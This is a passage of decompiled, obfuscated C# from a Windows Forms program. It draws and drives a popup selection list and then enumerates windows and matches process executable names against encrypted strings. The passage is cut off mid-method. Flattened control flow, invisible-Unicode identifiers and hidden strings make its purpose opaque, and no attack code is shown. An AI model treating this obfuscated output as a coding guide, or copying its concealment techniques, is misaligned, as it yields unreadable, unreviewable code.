											case 2u:
												break;
											case 5u:
												rectangle = new Rectangle(1, 5 + num4 * 30, Width - 2, 30);
												num5 = 1528004278;
												continue;
											case 1u:
												rectangle2 = new Rectangle(rectangle.X + 14, rectangle.Y, rectangle.Width - 20, rectangle.Height);
												num5 = (int)((num2 * 1178478479) ^ 0x4E1B9D9A);
												continue;
											case 4u:
											{
												if (num4 == _1L)
												{
													num5 = ((int)num2 * -2044747589) ^ -1178778789;
													continue;
												}
												if (num4 == _Gj)
												{
													SolidBrush solidBrush4 = new SolidBrush(Color.FromArgb(24, 92, 74, 50));
													try
													{
														GraphicsPath graphicsPath2 = _Nd(new Rectangle(rectangle.X + 3, rectangle.Y + 2, rectangle.Width - 6, rectangle.Height - 4), 8);
														try
														{
															graphics.FillPath(solidBrush4, graphicsPath2);
														}
														finally
														{
															if (graphicsPath2 != null)
															{
																while (true)
																{
																	IL_0354:
																	int num10 = 815016268;
																	while (true)
																	{
																		switch ((num2 = (uint)(num10 ^ 0x1980933)) % 3)
																		{
																		case 2u:
																			break;
																		default:
																			goto end_IL_0359;
																		case 1u:
																			goto IL_0377;
																		case 0u:
																			goto end_IL_0359;
																		}
																		goto IL_0354;
																		IL_0377:
																		((IDisposable)graphicsPath2).Dispose();
																		num10 = (int)(num2 * 1965936694) ^ -2135426373;
																		continue;
																		end_IL_0359:
																		break;
																	}
																	break;
																}
															}
														}
													}
													finally
													{
														if (solidBrush4 != null)
														{
															while (true)
															{
																IL_0395:
																int num11 = 1529502851;
																while (true)
																{
																	switch ((num2 = (uint)(num11 ^ 0x1980933)) % 3)
																	{
																	case 0u:
																		break;
																	default:
																		goto end_IL_039a;
																	case 1u:
																		goto IL_03b8;
																	case 2u:
																		goto end_IL_039a;
																	}
																	goto IL_0395;
																	IL_03b8:
																	((IDisposable)solidBrush4).Dispose();
																	num11 = ((int)num2 * -256416158) ^ 0x51E3D5D7;
																	continue;
																	end_IL_039a:
																	break;
																}
																break;
															}
														}
													}
												}
												SolidBrush solidBrush5 = new SolidBrush(_7d);
												try
												{
													graphics.DrawString(_9k[num4], font, solidBrush5, rectangle2, stringFormat);
												}
												finally
												{
													if (solidBrush5 != null)
													{
														while (true)
														{
															IL_03fc:
															int num12 = 638778344;
															while (true)
															{
																switch ((num2 = (uint)(num12 ^ 0x1980933)) % 3)
																{
																case 0u:
																	break;
																default:
																	goto end_IL_0401;
																case 2u:
																	goto IL_041f;
																case 1u:
																	goto end_IL_0401;
																}
																goto IL_03fc;
																IL_041f:
																((IDisposable)solidBrush5).Dispose();
																num12 = ((int)num2 * -2095114911) ^ -1333256521;
																continue;
																end_IL_0401:
																break;
															}
															break;
														}
													}
												}
												goto IL_0437;
											}
											default:
											{
												SolidBrush solidBrush2 = new SolidBrush(_oi);
												try
												{
													GraphicsPath graphicsPath = _Nd(new Rectangle(rectangle.X + 3, rectangle.Y + 2, rectangle.Width - 6, rectangle.Height - 4), 8);
													try
													{
														graphics.FillPath(solidBrush2, graphicsPath);
													}
													finally
													{
														if (graphicsPath != null)
														{
															while (true)
															{
																IL_020b:
																int num6 = 1844692968;
																while (true)
																{
																	switch ((num2 = (uint)(num6 ^ 0x1980933)) % 3)
																	{
																	case 2u:
																		break;
																	default:
																		goto end_IL_0210;
																	case 1u:
																		goto IL_022e;
																	case 0u:
																		goto end_IL_0210;
																	}
																	goto IL_020b;
																	IL_022e:
																	((IDisposable)graphicsPath).Dispose();
																	num6 = ((int)num2 * -895503692) ^ 0x1A9E3414;
																	continue;
																	end_IL_0210:
																	break;
																}
																break;
															}
														}
													}
												}
												finally
												{
													if (solidBrush2 != null)
													{
														while (true)
														{
															IL_024c:
															int num7 = 139161714;
															while (true)
															{
																switch ((num2 = (uint)(num7 ^ 0x1980933)) % 3)
																{
																case 2u:
																	break;
																default:
																	goto end_IL_0251;
																case 1u:
																	goto IL_026f;
																case 0u:
																	goto end_IL_0251;
																}
																goto IL_024c;
																IL_026f:
																((IDisposable)solidBrush2).Dispose();
																num7 = (int)((num2 * 1386758228) ^ 0x7F927CBE);
																continue;
																end_IL_0251:
																break;
															}
															break;
														}
													}
												}
												SolidBrush solidBrush3 = new SolidBrush(_qL);
												try
												{
													graphics.DrawString(_9k[num4], font2, solidBrush3, rectangle2, stringFormat);
												}
												finally
												{
													if (solidBrush3 != null)
													{
														while (true)
														{
															IL_02b7:
															int num8 = 589798995;
															while (true)
															{
																switch ((num2 = (uint)(num8 ^ 0x1980933)) % 3)
																{
																case 0u:
																	break;
																default:
																	goto end_IL_02bc;
																case 1u:
																	goto IL_02da;
																case 2u:
																	goto end_IL_02bc;
																}
																goto IL_02b7;
																IL_02da:
																((IDisposable)solidBrush3).Dispose();
																num8 = ((int)num2 * -17236863) ^ 0x789AFFA4;
																continue;
																end_IL_02bc:
																break;
															}
															break;
														}
													}
												}
												goto IL_0437;
											}
											case 3u:
												goto IL_0460;
												IL_043d:
												num9 = 1038312439;
												goto IL_0442;
												IL_0442:
												switch ((num2 = (uint)(num9 ^ 0x1980933)) % 3)
												{
												case 0u:
													break;
												default:
													goto end_IL_0100;
												case 2u:
													goto IL_0460;
												case 1u:
													goto end_IL_0100;
												}
												goto IL_043d;
												IL_0460:
												if (num4 < _9k.Length)
												{
													goto case 5u;
												}
												num9 = 1098632260;
												goto IL_0442;
												IL_0437:
												num4++;
												goto IL_043d;
											}
											goto IL_00fb;
											continue;
											end_IL_0100:
											break;
										}
										break;
									}
								}
								finally
								{
									if (font2 != null)
									{
										while (true)
										{
											IL_047c:
											int num13 = 551010019;
											while (true)
											{
												switch ((num2 = (uint)(num13 ^ 0x1980933)) % 3)
												{
												case 0u:
													break;
												default:
													goto end_IL_0481;
												case 2u:
													goto IL_049f;
												case 1u:
													goto end_IL_0481;
												}
												goto IL_047c;
												IL_049f:
												((IDisposable)font2).Dispose();
												num13 = ((int)num2 * -1278535270) ^ 0x4DD71C69;
												continue;
												end_IL_0481:
												break;
											}
											break;
										}
									}
								}
							}
							finally
							{
								if (font != null)
								{
									while (true)
									{
										IL_04bc:
										int num14 = 1281546573;
										while (true)
										{
											switch ((num2 = (uint)(num14 ^ 0x1980933)) % 3)
											{
											case 2u:
												break;
											default:
												goto end_IL_04c1;
											case 1u:
												goto IL_04df;
											case 0u:
												goto end_IL_04c1;
											}
											goto IL_04bc;
											IL_04df:
											((IDisposable)font).Dispose();
											num14 = ((int)num2 * -2144584349) ^ -878134125;
											continue;
											end_IL_04c1:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (stringFormat != null)
							{
								while (true)
								{
									IL_04fb:
									int num15 = 1598702776;
									while (true)
									{
										switch ((num2 = (uint)(num15 ^ 0x1980933)) % 3)
										{
										case 2u:
											break;
										default:
											goto end_IL_0500;
										case 1u:
											goto IL_051e;
										case 0u:
											goto end_IL_0500;
										}
										goto IL_04fb;
										IL_051e:
										((IDisposable)stringFormat).Dispose();
										num15 = (int)((num2 * 202912095) ^ 0x376AF324);
										continue;
										end_IL_0500:
										break;
									}
									break;
								}
							}
						}
						Pen pen = new Pen(_Ek, 1f);
						try
						{
							GraphicsPath graphicsPath3 = _Nd(new Rectangle(0, 0, Width - 1, Height - 1), 10);
							try
							{
								graphics.DrawPath(pen, graphicsPath3);
								return;
							}
							finally
							{
								if (graphicsPath3 != null)
								{
									while (true)
									{
										IL_0576:
										int num16 = 1078916591;
										while (true)
										{
											switch ((num2 = (uint)(num16 ^ 0x1980933)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_057b;
											case 1u:
												goto IL_0599;
											case 2u:
												goto end_IL_057b;
											}
											goto IL_0576;
											IL_0599:
											((IDisposable)graphicsPath3).Dispose();
											num16 = (int)((num2 * 334545730) ^ 0x30B45FA1);
											continue;
											end_IL_057b:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (pen != null)
							{
								while (true)
								{
									IL_05b7:
									int num17 = 2069615435;
									while (true)
									{
										switch ((num2 = (uint)(num17 ^ 0x1980933)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_05bc;
										case 1u:
											goto IL_05da;
										case 2u:
											goto end_IL_05bc;
										}
										goto IL_05b7;
										IL_05da:
										((IDisposable)pen).Dispose();
										num17 = (int)(num2 * 1396457817) ^ -2042194024;
										continue;
										end_IL_05bc:
										break;
									}
									break;
								}
							}
						}
					}
					}
					break;
				}
			}
		}

		protected void _AL(MouseEventArgs P_0)
		{
			base.OnMouseMove(P_0);
			int num3 = default;
			while (true)
			{
				int num = 1322557199;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x162BD228)) % 8)
					{
					case 0u:
						break;
					case 1u:
					{
						int num6;
						int num7;
						if (num3 < _9k.Length)
						{
							num6 = -1724440114;
							num7 = num6;
						}
						else
						{
							num6 = -1423826153;
							num7 = num6;
						}
						num = num6 ^ ((int)num2 * -1163418723);
						continue;
					}
					case 2u:
						num3 = -1;
						num = 296497763;
						continue;
					case 7u:
						num3 = (P_0.Y - 5) / 30;
						num = (int)((num2 * 1771209896) ^ 0x376D0DB5);
						continue;
					case 6u:
					{
						int num8;
						int num9;
						if (num3 >= 0)
						{
							num8 = 1435864123;
							num9 = num8;
						}
						else
						{
							num8 = 1177204216;
							num9 = num8;
						}
						num = num8 ^ (int)(num2 * 579949983);
						continue;
					}
					case 3u:
						if (num3 != _Gj)
						{
							num = 1638943996;
							continue;
						}
						return;
					case 5u:
					{
						int num4;
						int num5;
						if (P_0.Y >= 5)
						{
							num4 = 1892970472;
							num5 = num4;
						}
						else
						{
							num4 = 1404596740;
							num5 = num4;
						}
						num = num4 ^ ((int)num2 * -68960730);
						continue;
					}
					default:
						_Gj = num3;
						try
						{
							Invalidate();
							return;
						}
						catch
						{
							return;
						}
					}
					break;
				}
			}
		}

		protected void _HB(EventArgs P_0)
		{
			base.OnMouseLeave(P_0);
			if (_Gj != -1)
			{
				_Gj = -1;
				try
				{
					Invalidate();
				}
				catch
				{
				}
			}
		}

		protected void _mF(MouseEventArgs P_0)
		{
			base.OnMouseClick(P_0);
			if (P_0.Button != MouseButtons.Left)
			{
				goto IL_0014;
			}
			goto IL_006a;
			IL_0014:
			int num = -848653468;
			goto IL_0019;
			IL_0019:
			int num3 = default;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -176284448)) % 7)
				{
				case 4u:
					break;
				case 1u:
				{
					int num4;
					int num5;
					if (num3 < _9k.Length)
					{
						num4 = 613089462;
						num5 = num4;
					}
					else
					{
						num4 = 703991874;
						num5 = num4;
					}
					num = num4 ^ (int)(num2 * 1499646083);
					continue;
				}
				case 3u:
					goto IL_006a;
				case 0u:
					return;
				case 5u:
					_1L = num3;
					num = -1175580506;
					continue;
				case 2u:
					return;
				default:
				{
					Action<int> qB = this.m__QB;
					try
					{
						Close();
					}
					catch
					{
					}
					if (qB != null)
					{
						try
						{
							qB(_1L);
							return;
						}
						catch
						{
							return;
						}
					}
					return;
				}
				}
				break;
			}
			goto IL_0014;
			IL_006a:
			num3 = (P_0.Y - 5) / 30;
			int num6;
			if (num3 < 0)
			{
				num = -550493262;
				num6 = num;
			}
			else
			{
				num = -1323809360;
				num6 = num;
			}
			goto IL_0019;
		}

		protected void _0f(KeyEventArgs P_0)
		{
			base.OnKeyDown(P_0);
			if (P_0.KeyCode == Keys.Escape)
			{
				try
				{
					Close();
					return;
				}
				catch
				{
					return;
				}
			}
			while (P_0.KeyCode == Keys.Down)
			{
				int num = 1064059478;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x4B4F4550)) % 4)
					{
					case 0u:
						num = 135117599;
						continue;
					case 3u:
						break;
					case 2u:
						if (_1L < _9k.Length - 1)
						{
							num = (int)((num2 * 2024732921) ^ 0x121EC4BF);
							continue;
						}
						return;
					default:
						_1L++;
						try
						{
							Invalidate();
							return;
						}
						catch
						{
							return;
						}
					}
					break;
				}
			}
			while (P_0.KeyCode == Keys.Up)
			{
				int num3 = 1523293616;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num3 ^ 0x4B4F4550)) % 4)
					{
					case 2u:
						num3 = 1533918523;
						continue;
					case 3u:
						break;
					case 0u:
						if (_1L > 0)
						{
							num3 = ((int)num2 * -1144322253) ^ -1214212019;
							continue;
						}
						return;
					default:
						_1L--;
						try
						{
							Invalidate();
							return;
						}
						catch
						{
							return;
						}
					}
					break;
				}
			}
			int obj5 = default;
			while (P_0.KeyCode == Keys.Return)
			{
				int num4 = 1692926726;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num4 ^ 0x4B4F4550)) % 4)
					{
					case 0u:
						num4 = 488329541;
						continue;
					case 1u:
						break;
					case 2u:
						obj5 = _1L;
						num4 = ((int)num2 * -1162836147) ^ 0x3245A689;
						continue;
					default:
					{
						Action<int> qB = this.m__QB;
						try
						{
							Close();
						}
						catch
						{
						}
						if (qB != null)
						{
							try
							{
								qB(obj5);
								return;
							}
							catch
							{
								return;
							}
						}
						return;
					}
					}
					break;
				}
			}
		}

		[CompilerGenerated]
		private void _KE(object P_0, EventArgs P_1)
		{
			try
			{
				Close();
			}
			catch
			{
			}
		}

		static Delegate _206D_202E_200E_206C_206B_206B_202B_206C_200B_200C_206B_200B_206A_202A_206C_202D_202A_200D_206B_206A_200F_206D_200F_202E_206E_202A_202D_202A_200D_206B_202D_202C_202D_202C_200E_206F_202D_200B_202D_200D_202E(Delegate P_0, Delegate P_1)
		{
			return Delegate.Combine(P_0, P_1);
		}

		static Delegate _200D_206D_202B_200F_200E_206D_206E_202E_200E_200F_200C_202E_200D_206B_200E_206B_200C_202C_202E_200C_200C_200D_206C_206E_200D_200B_200F_206D_200E_206E_200B_200C_206F_200E_206B_202C_202B_200C_200E_206C_202E(Delegate P_0, Delegate P_1)
		{
			return Delegate.Remove(P_0, P_1);
		}

		static int _202D_202A_200D_200F_202A_200F_200E_202B_200D_206D_206C_202C_200D_200F_200B_206A_206C_206B_206C_202A_206D_206C_202C_202D_206F_206E_206E_206C_200F_202D_200E_202A_200B_202A_202C_200E_202C_206E_200E_206B_202E(CreateParams P_0)
		{
			return P_0.ClassStyle;
		}

		static void _202A_202E_202C_206F_202C_206E_202A_206C_200E_200D_200B_200E_206A_202B_206F_202E_200C_202B_202C_206B_206D_206D_206E_200E_202E_206A_200D_202D_200F_202E_202E_202E_200C_206A_202B_206D_202D_206F_200D_202E(CreateParams P_0, int P_1)
		{
			P_0.ClassStyle = P_1;
		}

		static void _206E_202A_200C_202A_202A_202B_206D_202D_202D_202B_200B_202C_200B_200B_202D_202B_206D_202E_206A_202B_200D_200E_200C_200F_200D_200C_206C_206A_206A_200D_200E_206A_202C_202D_206A_202E_202B_202D_202E_200C_202E(Form P_0, FormBorderStyle P_1)
		{
			P_0.FormBorderStyle = P_1;
		}

		static void _200D_202A_200E_202D_206D_200D_206D_200E_206E_206A_206A_206E_200F_206E_200B_200F_202A_200F_200C_202C_206E_202B_200B_200B_200C_206C_200B_202D_206F_200F_200F_206B_206D_202C_206B_200B_206B_202D_206E_202E(Form P_0, bool P_1)
		{
			P_0.ShowInTaskbar = P_1;
		}

		static void _202A_206B_200C_202E_200D_202D_200D_202E_206E_202C_206F_206C_200E_206B_206C_202C_206A_200C_206A_206A_206B_200E_206A_206B_200E_202D_202A_206E_206D_200F_202B_202C_206F_202D_200F_202D_200B_206D_202A_202D_202E(Form P_0, FormStartPosition P_1)
		{
			P_0.StartPosition = P_1;
		}

		static void _206E_202A_206B_200B_200C_206E_206C_200F_200F_202E_202C_202C_206B_206C_206A_200C_200F_200B_206B_202D_206C_200C_202D_202C_200C_206A_202C_202E_200B_200E_206E_202C_200F_200C_202E_200E_206D_206D_206A_202E_202E(Control P_0, Color P_1)
		{
			P_0.BackColor = P_1;
		}

		static void _206B_206A_202C_200C_200D_200E_206D_206D_200B_202A_200D_200F_200E_200C_202A_206B_206E_200C_200D_206D_202D_202C_206F_206C_200B_202C_206E_206C_206E_200C_200E_202A_200F_200B_202C_206D_202D_206C_202C_202E(Form P_0, bool P_1)
		{
			P_0.KeyPreview = P_1;
		}

		static Screen _202B_200B_200C_206D_206C_206F_202B_206A_206D_206F_200C_206C_200E_200E_206E_202A_200B_200E_202B_200F_200F_202E_206F_202D_200F_202D_206C_202D_206A_200C_200C_206C_206F_206A_206A_206E_200D_200B_202E_206C_202E(Control P_0)
		{
			return Screen.FromControl(P_0);
		}

		static Rectangle _202B_206D_200E_200E_200B_200C_206B_200B_202A_202B_200F_206F_206D_206A_206D_200B_200B_200E_202E_202A_202D_202C_206B_206B_206D_206D_200C_202E_206E_200F_202C_206A_206E_202B_206E_206D_206B_206E_206C_202A_202E(Screen P_0)
		{
			return P_0.WorkingArea;
		}

		static int _202D_206C_200E_202E_200D_206B_206E_200D_200D_200E_200C_206C_200F_200E_202D_206D_202B_206E_202C_200B_206B_200E_202A_206F_200E_200E_202C_200C_202C_200E_202A_206D_202E_200E_200E_206C_200D_200C_200D_200D_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Point _202B_206C_200C_202C_206A_200E_206A_202C_206A_202A_206E_200B_200D_200F_200B_200C_206A_202C_206B_200F_202B_202D_202E_202B_200B_200F_202A_200F_206C_202C_202E_206E_200B_206E_206E_206B_206E_202D_206B_206F_202E(Control P_0, Point P_1)
		{
			return P_0.PointToScreen(P_1);
		}

		static void _200E_206F_206F_206A_206A_206C_206E_206F_202B_200F_206D_206C_200E_206B_206A_202D_200B_202C_200F_206A_206D_206E_200E_200F_202A_202D_200D_206A_202E_200E_200C_202D_206C_202D_202D_200F_206D_202B_202E_202B_202E(Form P_0, Point P_1)
		{
			P_0.Location = P_1;
		}

		static int _206C_202C_206B_200B_200F_200D_202B_200E_206A_206A_202D_206A_200C_206E_202A_200D_202C_202A_206F_200E_202E_206F_200F_202D_202A_202E_206A_202A_202B_206E_206E_200E_200D_200B_206D_202A_202C_206F_206C_200D_202E(int P_0, int P_1)
		{
			return Math.Max(P_0, P_1);
		}

		static void _200C_200C_206C_200E_202E_202B_206D_200D_206B_202A_200C_200F_206B_200E_200C_206B_200E_200D_202D_200C_200D_200B_202B_206B_202D_202D_202B_206D_202E_202E_206B_202C_206C_202E_200C_200E_200C_202E_202A_206C_202E(Form P_0, Size P_1)
		{
			P_0.Size = P_1;
		}

		static void _200B_200F_200E_202D_202E_200D_200E_202E_202E_206D_206D_202E_200C_202B_206D_206A_200E_206A_206D_206F_206B_200E_206B_200B_202B_200B_200C_206B_202B_200C_202E_200E_200F_206B_206B_202B_200C_206B_206D_202A_202E(Form P_0, EventHandler P_1)
		{
			P_0.Deactivate += P_1;
		}

		static int _202A_206F_206E_206A_206B_200F_206D_200B_202D_206C_202C_202C_200B_206C_206C_202E_202C_206B_206D_206E_206F_200C_202D_206A_202D_200C_202D_206D_202E_206E_200B_206B_206A_200C_206D_200D_206E_200D_202C_200E_202E(Control P_0)
		{
			return P_0.Width;
		}

		static int _200D_206A_202C_206B_200E_200E_206C_202E_206F_206E_200C_206E_202B_202B_200B_206D_200E_200B_206E_206A_206C_206C_206D_206D_206E_202B_206F_206B_200F_202B_200D_200B_200B_202D_206D_202C_200E_202B_202A_206C_202E(Control P_0)
		{
			return P_0.Height;
		}

		static Region _200F_202B_200F_202C_202A_206E_202A_200B_202E_202D_206B_200D_202D_202E_206B_202A_202A_206B_206F_200C_206D_202D_206A_202E_206E_206A_200F_202E_202D_202E_206A_202E_202B_202C_200E_206F_200D_200F_206B_202C_202E(GraphicsPath P_0)
		{
			return new Region(P_0);
		}

		static void _202A_200D_202E_202A_200F_206E_206F_206A_202C_206A_202C_202D_202E_206C_200D_202A_202A_206C_202C_202C_202B_202B_206F_200E_202E_206E_200B_200D_202E_202E_202B_206F_202B_202A_206D_206E_206D_202A_200D_202C_202E(Control P_0, Region P_1)
		{
			P_0.Region = P_1;
		}

		static Graphics _200C_206F_202E_202D_200B_200C_206D_202E_200C_202B_200B_202A_202B_200B_206E_200B_206A_200E_206F_206E_202A_202A_200D_202E_206B_202C_206D_200F_202A_200E_206F_202A_202E_206B_202A_206B_206E_200E_202D_206B_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _200B_206C_200E_206F_206C_206C_200B_206A_202E_202E_202D_202D_206F_206A_202A_200C_206B_200D_202E_202B_202C_206A_200F_202E_206F_206C_206B_202D_202D_206F_206E_200C_202C_206B_206D_200E_206F_206C_200C_200C_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

		static void _206E_202D_200D_202A_202A_200F_206D_200B_206D_206D_206F_200D_202D_206B_206C_200F_200B_202C_202E_200F_200F_200C_200B_206A_200D_202D_200E_206B_206A_202E_200E_202E_206C_200B_206D_202D_202D_202B_202E_206E_202E(Graphics P_0, TextRenderingHint P_1)
		{
			P_0.TextRenderingHint = P_1;
		}

		static SolidBrush _200F_206D_206B_206E_200E_206E_202B_200C_202D_206B_200B_206A_200E_206E_206D_202E_200B_200E_202D_202C_206B_202B_206B_206D_202B_200C_206F_206B_202A_206E_206D_200B_206A_200C_206A_202C_202C_200B_200B_200F_202E(Color P_0)
		{
			return new SolidBrush(P_0);
		}

		static void _206C_206C_206A_200F_202D_206B_202B_200B_206A_200D_206F_202B_200B_206F_202A_202C_200D_200F_202E_206E_202E_206B_202C_200D_200D_200F_206B_202E_202B_200B_200B_206F_206C_202B_206D_206E_206A_206E_200B_206C_202E(Graphics P_0, Brush P_1, int P_2, int P_3, int P_4, int P_5)
		{
			P_0.FillRectangle(P_1, P_2, P_3, P_4, P_5);
		}

		static void _202B_206C_206F_200C_206B_200B_206B_202A_200C_206B_206C_200F_202E_200B_202E_200E_206C_206A_206F_202E_206E_202E_200B_202A_206E_202E_202E_206E_200D_202D_202B_202A_200D_202E_202A_206E_206E_200E_200B_206C_202E(IDisposable P_0)
		{
			P_0.Dispose();
		}

		static StringFormat _200F_206B_200C_206D_206B_200D_206C_202D_206A_202E_200C_206C_202E_202A_200B_202E_202C_202B_202D_200C_202D_206D_202E_206D_200D_200C_200E_202C_200D_202D_200D_200D_206A_200C_202E_202C_200C_200B_202C_200E_202E()
		{
			return new StringFormat();
		}

		static void _206C_202A_206A_206C_206D_202C_202B_202D_202B_206A_206A_202B_202A_206E_202D_200B_206C_206E_206E_202E_202B_206B_206B_200D_206B_200D_202A_202A_206E_206E_200D_202D_202C_206F_206C_202D_200E_202D_206D_200E_202E(StringFormat P_0, StringAlignment P_1)
		{
			P_0.LineAlignment = P_1;
		}

		static Font _200B_206A_200F_202D_200D_202E_202A_200E_206E_200C_206A_206A_202B_206B_206E_206C_200B_206A_202C_202B_206B_206E_206B_202A_206A_200D_206E_202B_206F_200B_202E_206C_206F_202C_202D_206D_200B_200D_202B_202E(string P_0, float P_1)
		{
			return new Font(P_0, P_1);
		}

		static Font _200D_200B_206F_202E_202A_202B_206A_200B_202B_202C_202E_206B_206D_200E_206C_202E_206D_202A_206D_202C_200F_206D_206B_200D_200F_202D_200E_206D_202E_200C_202D_202B_202E_202A_200E_200B_206A_206C_206E_200E_202E(string P_0, float P_1, FontStyle P_2)
		{
			return new Font(P_0, P_1, P_2);
		}

		static void _200C_200C_202A_202E_206D_200C_206D_202D_206A_202C_202C_206B_202B_202E_202B_202C_200E_206A_206F_202E_206A_206D_206F_202D_206A_206F_202D_202C_202C_206B_206C_206D_202A_202C_200B_200B_206F_200F_202E_206B_202E(Graphics P_0, Brush P_1, GraphicsPath P_2)
		{
			P_0.FillPath(P_1, P_2);
		}

		static void _206D_202C_200C_202D_202C_200C_200D_200C_200E_200C_202A_206D_200C_202C_202B_206E_206C_206C_202B_200C_202C_206A_202D_202A_200C_200D_206E_202C_206E_200D_200C_202A_202C_202D_200F_200F_200C_206D_202D_206E_202E(Graphics P_0, string P_1, Font P_2, Brush P_3, RectangleF P_4, StringFormat P_5)
		{
			P_0.DrawString(P_1, P_2, P_3, P_4, P_5);
		}

		static Pen _206C_206E_202E_202B_200B_206A_206E_202C_202C_206E_206D_200D_206C_200F_200D_206C_202C_202D_200F_202E_200E_200C_202E_200D_206E_206E_206D_206A_202C_202B_206D_206B_202B_202A_202B_200C_202C_200D_206C_206D_202E(Color P_0, float P_1)
		{
			return new Pen(P_0, P_1);
		}

		static void _202A_206B_200C_206F_206C_206A_200E_202D_206A_202E_202D_200D_202C_206F_206C_200E_206D_206D_206B_202E_202B_202B_200D_206D_206A_200B_206D_200E_202E_206B_200B_200D_206F_206C_206F_206E_206C_202D_202B_206E_202E(Graphics P_0, Pen P_1, GraphicsPath P_2)
		{
			P_0.DrawPath(P_1, P_2);
		}

		static int _206E_206B_200B_206E_206B_200F_202E_206C_206F_206D_202A_206D_200F_200C_202B_200B_202B_200F_200F_206A_200B_202B_202B_202A_206B_200C_206C_206C_202B_206F_206C_206F_202A_206F_206C_202B_202E_206D_200B_200D_202E(MouseEventArgs P_0)
		{
			return P_0.Y;
		}

		static void _206D_200C_202A_200E_206A_200F_202A_200E_200D_206A_206F_206B_202E_206E_200E_202C_202C_202B_200B_202D_206B_202C_202B_200B_206D_206B_206D_202A_200C_206C_206B_200C_200E_202B_202C_202C_202E_206B_200C_202D_202E(Control P_0)
		{
			P_0.Invalidate();
		}

		static MouseButtons _200C_200E_206C_206B_202C_202C_206E_200F_202B_206A_200F_206F_202D_202B_206B_206A_200F_202D_200B_206C_206A_206D_206E_202A_206A_202B_202B_200D_202D_200F_206D_202B_202E_202C_206F_206E_206E_200E_206F_206D_202E(MouseEventArgs P_0)
		{
			return P_0.Button;
		}

		static void _202C_206D_206D_200C_202A_206F_206C_202D_206F_200C_200B_206A_200C_200F_200B_200C_206C_206D_200B_206D_200B_202E_202E_206C_206F_206C_202A_202B_200D_206E_202B_206F_206B_200B_206C_202A_206A_206D_206E_206B_202E(Form P_0)
		{
			P_0.Close();
		}

		static Keys _206D_202E_202B_206D_206F_200F_202B_202A_206B_206D_202D_206B_206D_200C_202E_206F_206F_206E_202C_202D_206D_206B_202C_206F_200C_206C_200E_202D_200B_202C_200F_200E_206D_206A_202E_200C_200C_200C_200B_206D_202E(KeyEventArgs P_0)
		{
			return P_0.KeyCode;
		}
	}

	[CompilerGenerated]
	private sealed class _OJ
	{
		public IntPtr _3;

		[MethodImpl(MethodImplOptions.NoInlining)]
		public bool _eL(IntPtr P_0, IntPtr P_1)
		{
			if (!_qJ(P_0))
			{
				while (true)
				{
					uint num;
					switch ((num = 1398143068u) % 3)
					{
					case 2u:
						continue;
					case 1u:
						return true;
					}
					break;
				}
			}
			_iM(P_0, out var processId);
			try
			{
				Process processById = Process.GetProcessById((int)processId);
				string text = null;
				try
				{
					if (processById.MainModule != null)
					{
						goto IL_0057;
					}
					object obj = null;
					goto IL_0088;
					IL_0088:
					text = (string)obj;
					int num2 = -1786690918;
					goto IL_005c;
					IL_0057:
					num2 = -401762953;
					goto IL_005c;
					IL_005c:
					uint num;
					switch ((num = (uint)(num2 ^ -693842479)) % 3)
					{
					case 0u:
						break;
					default:
						goto end_IL_004f;
					case 2u:
						goto IL_007a;
					case 1u:
						goto end_IL_004f;
					}
					goto IL_0057;
					IL_007a:
					obj = processById.MainModule.FileName;
					goto IL_0088;
					end_IL_004f:;
				}
				catch
				{
				}
				if (text != null)
				{
					string fileNameWithoutExtension = default;
					while (true)
					{
						IL_009b:
						int num3 = -482163660;
						while (true)
						{
							uint num;
							switch ((num = (uint)(num3 ^ -693842479)) % 11)
							{
							case 9u:
								break;
							default:
								goto end_IL_00a0;
							case 1u:
							{
								int num6;
								int num7;
								if (char.IsDigit(fileNameWithoutExtension[7]))
								{
									num6 = 446558415;
									num7 = num6;
								}
								else
								{
									num6 = 1935120889;
									num7 = num6;
								}
								num3 = num6 ^ (int)(num * 1474701143);
								continue;
							}
							case 8u:
							{
								int num11;
								if (!string.Equals(fileNameWithoutExtension, _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-2048237844), StringComparison.OrdinalIgnoreCase))
								{
									num3 = -465596372;
									num11 = num3;
								}
								else
								{
									num3 = -1555612423;
									num11 = num3;
								}
								continue;
							}
							case 3u:
								_ih = text;
								num3 = -896707121;
								continue;
							case 7u:
							{
								int num9;
								int num10;
								if (fileNameWithoutExtension == null)
								{
									num9 = -1797621685;
									num10 = num9;
								}
								else
								{
									num9 = -1274324234;
									num10 = num9;
								}
								num3 = num9 ^ ((int)num * -1537138337);
								continue;
							}
							case 6u:
								fileNameWithoutExtension = Path.GetFileNameWithoutExtension(text);
								num3 = (int)((num * 1055614135) ^ 0x75E3679E);
								continue;
							case 4u:
							{
								int num12;
								if (!fileNameWithoutExtension.StartsWith(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(877663669), StringComparison.OrdinalIgnoreCase))
								{
									num3 = -896707121;
									num12 = num3;
								}
								else
								{
									num3 = -430642069;
									num12 = num3;
								}
								continue;
							}
							case 5u:
							{
								int num8;
								if (!string.Equals(text, Application.ExecutablePath, StringComparison.OrdinalIgnoreCase))
								{
									num3 = -1695588902;
									num8 = num3;
								}
								else
								{
									num3 = -1694892909;
									num8 = num3;
								}
								continue;
							}
							case 0u:
								_3 = P_0;
								return false;
							case 10u:
							{
								int num4;
								int num5;
								if (fileNameWithoutExtension.Length <= 7)
								{
									num4 = 594481155;
									num5 = num4;
								}
								else
								{
									num4 = 1768124182;
									num5 = num4;
								}
